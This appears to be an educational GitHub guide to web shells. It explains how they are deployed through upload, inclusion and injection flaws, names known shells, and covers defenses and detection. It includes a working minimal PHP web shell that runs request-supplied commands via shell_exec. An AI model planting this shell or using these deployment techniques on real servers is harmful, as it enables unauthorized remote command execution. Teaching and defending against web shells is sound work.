
# Web Shell Guide

## 📖 Introduction

A **web shell** is a script that can be uploaded to a web server to enable remote administration. 
Attackers often use web shells to execute commands, browse files, and maintain access after exploiting vulnerabilities.

⚠️ **Disclaimer**: This guide is for **educational and ethical purposes only**. Use web shells only in authorized penetration testing environments.

---

## 🧠 What is a Web Shell?

A **web shell** is typically a text-based script (PHP, ASP, JSP, etc.) uploaded to a vulnerable web server.
Once uploaded, it allows an attacker to interact with the server’s operating system commands via a browser.

**Example workflow:**
1. Find a vulnerability that allows file upload or code execution.
2. Upload a malicious script (web shell).
3. Access the script through a browser to execute server commands.

---

## 🔍 Common Vulnerabilities Used to Deploy Web Shells

1. **Unrestricted File Upload**
   - Allows uploading any file without checking the extension or contents.
2. **Remote File Inclusion (RFI)**
   - Includes a remote script from an attacker-controlled server.
3. **Local File Inclusion (LFI) with Log Poisoning**
   - Writes malicious code to logs, then includes them to execute.
4. **Command Injection**
   - Exploits unsanitized user input to run shell commands.
5. **SQL Injection with File Write**
   - Writes a shell to disk via `SELECT ... INTO OUTFILE` in MySQL.

---

## 🛠️ Building Your Own Web Shell (Safe Lab Example)

Here’s a **minimal PHP shell** for testing only:

```php
<?php
if(isset($_REQUEST['cmd'])) {
    echo "<pre>" . shell_exec($_REQUEST['cmd']) . "</pre>";
}
?>
```

**How to test in a lab:**
1. Create a local PHP server:
   ```bash
   php -S localhost:8000
   ```
2. Save the shell as `shell.php` in the server directory.
3. Access it in browser:
   ```
   http://localhost:8000/shell.php?cmd=whoami
   ```

---

## 📈 Advanced Web Shells

- **c99 shell**, **r57 shell** – classic PHP shells with file browsers, database managers, etc.
- **China Chopper** – popular tiny ASP/PHP shell.
- **WSO Shell** – PHP shell with admin tools.

⚠️ Never use advanced shells on unauthorized systems.

---

## 🔒 Defenses Against Web Shells

1. **Restrict File Uploads**
   - Allow only specific file types, verify MIME types, scan file contents.
2. **Disable Dangerous PHP Functions**
   - Disable `exec`, `shell_exec`, `system`, `passthru`.
3. **Web Application Firewall (WAF)**
   - Block known shell signatures.
4. **Monitor Logs**
   - Detect suspicious file access or uploads.
5. **Keep Software Updated**
   - Patch vulnerabilities promptly.

---

## 🧩 Web Shell Detection

- Search for suspicious files:
  ```bash
  find /var/www/html -type f -name "*.php" -exec grep -i "shell_exec" {} \;
  ```
- Use **Antivirus** or **YARA rules** to scan for known shells.

---

## 📚 Further Reading

- [OWASP Web Shell](https://owasp.org/www-community/Web_Shell)
- [MITRE ATT&CK: Web Shells](https://attack.mitre.org/techniques/T1505/003/)

---

## ⚠️ Final Note

This guide aims to teach you how web shells work, so you can **defend** against them.
Always work within **legal boundaries**.

---

*Created by [whalesesy](https://github.com/whalesesy)*
